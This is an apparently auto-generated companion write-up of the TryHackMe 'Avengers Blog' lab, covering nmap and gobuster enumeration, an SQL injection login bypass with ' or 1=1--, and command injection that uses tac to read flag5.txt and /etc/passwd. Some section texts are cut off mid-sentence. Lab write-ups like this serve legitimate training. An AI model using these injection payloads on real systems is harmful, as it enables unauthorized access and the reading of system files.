# Avengers Blog

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-75B0E7C2B8B10792`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Avengers Blog.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Avengers%20Blog.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Connect to our network and deploy the Avengers Blog machine This machine may take 5-10 minutes to load fully. Connect to our network by going to your access page. This is important as you will not be able to access the machine without connecting! Deploy the machine by clicking the green "Deploy" button on this task and access its webserver.

## Concept

Connect to our network and deploy the Avengers Blog machine This machine may take 5-10 minutes to load fully. Connect to our network by going to your access page. This is important as you will not be able to access the machine without connecting! Deploy the machine by clicking the green "Deploy" button on this task and access its webserver.

## Objective

Reproduce the documented solution for Avengers Blog and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Cookies
- Enumeration and FTP
- GoBuster
- SQL Injection

## Tools

nmap, gobuster, dirb, file

## Phases

### analysis: Cookies

HTTP Cookies is a small piece of data sent from a website and stored on the user's computer by the user's web browser while the user is browsing. They're intended to remember things such as your login information, items in your shopping cart or language you prefer. Advertisers can use also tracking cookies to identify which sites you've previously visited or where about's on a web-page you've clicked. Some tracking cookies have become so intrusive, many anti-virus programs classify them as spywa

Documented artifact:
view-source:http://{target_ip}/js/script.js

document.cookie = "flag1=cookie_secrets; expires=Thu, 18 Dec 2050 12:00:00 UTC";

### enumeration: Enumeration and FTP

In this task we will scan the machine with nmap (a network scanner) and access the FTP service using reusable credentials. Lets get started by scanning the machine, you will need nmap. If you don't have the application installed you can use our web-based AttackBox that has nmap pre-installed. In your terminal, execute the following command: nmap -v This will scan the machine and determine what services on which ports are running. For this machine, you will see the following ports open: Port 80 h

**Expected:** ┌──(kali㉿kali)-[~]
└─$ sudo nmap -sC {target_ip}
Starting Nmap 7.92 ( https://nmap.org ) at 2022-10-03 15:59 EDT
Nmap scan report for {target_ip}
Host is up (0.23s latency).
Not shown: 997 closed tcp ports (reset)
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
| ssh-hostkey: 
|   2048 83:98:6b:eb:bc:97:3a:26:88:4e:49:a6:56:8f:4e:13 (RSA)
|   256 7b:fe:cc:aa:d9:84:bc:dd:dc:df:24:2b:47:dc:d0:5e (ECDSA)
|_  256 03:90:33:53:97:86:70:f1:65:6c:62:14:1f:29:fa:2f (ED25519)
80/tcp open  http
|_http-title: Avengers! Assemble!

Nmap done: 1 IP address (1 host up) scanned in 11.26 seconds
zsh: segmentation fault  sudo nmap -sC {target_ip}

┌──(kali㉿kali)-[~]
└─$ ftp {target_ip}         
Connected to {target_ip}.
220 (vsFTPd 3.0.3)
Name ({target_ip}:kali): anonymous
530 Permission denied.
ftp: Login failed
ftp> groot
?Invalid command.
ftp> exit
221 Goodbye.
                                                                          
┌──(kali㉿kali)-[~]
└─$ ftp {target_ip}
Connect

### analysis: GoBuster

Lets use a fast directory discovery tool called GoBuster. This program will locate a directory that you can use to login to Mr. Starks Tarvis portal! GoBuster is a tool used to brute-force URIs (directories and files), DNS subdomains and virtual host names. For this machine, we will focus on using it to brute-force directories. You can either download GoBuster, or use the Kali Linux machine that has it pre-installed. Lets run GoBuster with a wordlist (on Kali they're located under /usr/share/wor

**Expected:** ┌──(kali㉿kali)-[~]
└─$ gobuster dir -u http://{target_ip} -w /usr/share/wordlists/dirb/common.txt -t 60
===============================================================
Gobuster v3.1.0
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}
[+] Method:                  GET
[+] Threads:                 60
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.1.0
[+] Timeout:                 10s
===============================================================
2022/10/03 16:04:22 Starting gobuster in directory enumeration mode
===============================================================
/assets               (Status: 301) [Size: 179] [--> /assets/]
/css                  (Status: 301) [Size: 173] [--> /css/]   
/Home                 (Status: 302) [Size: 23] [--> /]        
/home

### exploitation: SQL Injection

You should now see the following page above. We're going to manually exploit this page using an attack called SQL injection. SQL Injection is a code injection technique that manipulates an SQL query. You can execute you're own SQL that could destroy the database, reveal all database data (such as usernames and passwords) or trick the web server in authenticating you. To exploit SQL, we first need to know how it works. A SQL query could be SELECT * FROM Users WHERE username = {User Input} AND pas

Documented artifact:
Username
      
      Password
      
      Sign in
      
      &copy; Avengers 2012 - 2019

so as username

' or 1=1--

pass 

' or 1=1--

looking view-source:http://{target_ip}/home

223 lines

**Expected:** reveal all database data (such as usernames and passwords) or trick the web server in authenticating you.

### analysis: Remote Code Execution and Linux

You should be logged into the Jarvis access panel! Here we can execute commands on the machine.. I wonder if we can exploit this to read files on the system. Try executing the ls command to list all files in the current directory. Now try joining 2 Linux commands together to list files in the parent directory: cd ../; ls doing so will show a file called flag5.txt, we can add another command to read this file: cd ../; ls; cat flag5.txt But oh-no! The cat command is disallowed! We will have to thi

```bash
cd ..; ls; tac flag5.txt

Command results

avengers
flag5.txt
d335e2d13f36558ba1e67969a1718af7

tac /etc/passwd

groot:x:1001:1001:,,,:/home/groot:/bin/bash
ftp:x:112:116:ftp daemon,,,:/srv/ftp:/usr/sbin/nologin
mysql:x:111:115:MySQL Server,,,:/nonexistent:/bin/false
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
pollinate:x:110:1::/var/cache/pollinate:/bin/false
sshd:x:109:65534::/run/sshd:/usr/sbin/nologin
landscape:x:108:112::/var/lib/landscape:/usr/sbin/nologin
dnsmasq:x:107:65534:dnsmasq,,,:/var/lib/misc:/usr/sbin/nologin
uuidd:x:106:110::/run/uuidd:/usr/sbin/nologin
lxd:x:105:65534::/var/lib/lxd/:/bin/false
_apt:x:104:65534::/nonexistent:/usr/sbin/nologin
messagebus:x:103:107::/nonexistent:/usr/sbin/nologin
syslog:x:102:106::/home/syslog:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd/resolve:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd/netif:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
games:x:5:60:games:/usr/games:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
sys:x:3:3:sys:/dev:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
root:x:0:0:root:/root:/bin/bash

tac /etc/shadow
Command disallowed

   
      async function runCommand(commandStr) {
        return new Promise(async function(resolve, reject) {
        /*  $.getJSON("/command/" + command, function(result){
            return resolve(result)
          })*/

		$.post('/command', { command: commandStr }, async function(response) {
        	  return resolve(response)
		})
	})

      }

      document.getElementById("command").addEventListener("keyup", async function(event) {
        if (event.keyCode === 13) {
          event.preventDefault();
          const data = await runCommand(event.target.value)
          document.querySelector('#command-results').innerHTML = "Command results" + data
          document.querySelector('#command-results').style.display = 'block'
        }
      });

      const particlesJSON = {
      "particles": {
              "number": {
                  "value": 50,
                  "density": {
                      "enable": true,
                      "value_area": 700 //Denser the smaller the number.
                  }
              },
              "color": { //The color for every node, not the
```

**Expected:** show a file called flag5.

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Avengers Blog.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Avengers%20Blog.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
